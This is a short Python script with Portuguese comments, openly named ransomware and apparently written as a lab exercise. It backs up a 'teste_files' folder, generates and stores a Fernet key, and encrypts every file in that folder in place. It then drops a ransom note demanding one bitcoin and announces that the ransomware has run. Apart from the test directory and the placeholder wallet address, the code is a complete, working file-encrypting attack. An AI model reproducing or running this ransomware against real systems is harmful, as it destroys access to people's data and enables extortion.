from cryptography.fernet import Fernet
import os
import shutil


# 1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    if os.path.exists("chave.key"):
        print("A chave já existe. Mantendo a atual.")
        return
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)


# 2. Carregar a chave salva
def carregar_chave():
    with open("chave.key", "rb") as chave_file:
        return chave_file.read()


# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)


# 4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista


# 5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA_ISSO.txt", "w", encoding="utf-8") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 1 bitcoin para o endereço x e envie o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para recuperar seus dados!\n")


# 6. Backup dos arquivos originais
def fazer_backup():
    if os.path.exists("teste_files_backup"):
        print("Backup já existe. Mantendo o backup atual.")
        return
    shutil.copytree("teste_files", "teste_files_backup")
    print("Backup criado em teste_files_backup")


# 7. Execução principal
def main():
    fazer_backup()
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("teste_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransomware executado! Arquivos criptografados!")


if __name__ == "__main__":
    main()
